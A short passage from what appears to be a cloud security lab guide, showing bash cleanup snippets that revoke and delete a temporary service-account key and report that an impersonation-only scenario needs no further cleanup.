        --iam-account="$STARTING_SA_EMAIL" --quiet 2>/dev/null || true
    rm -f /tmp/starting-sa-key.json
    echo -e "${GREEN}✓ Revoked and removed temporary key${NC}"
fi
echo ""
```

#### No Cleanup Required

For scenarios that only involve impersonation with no out-of-band bindings:
```bash
echo -e "${YELLOW}Checking for artifacts...${NC}"
echo "This scenario only involves service account impersonation and does not create any persistent out-of-band artifacts."
echo -e "${GREEN}✓ No cleanup required${NC}"
echo ""
```
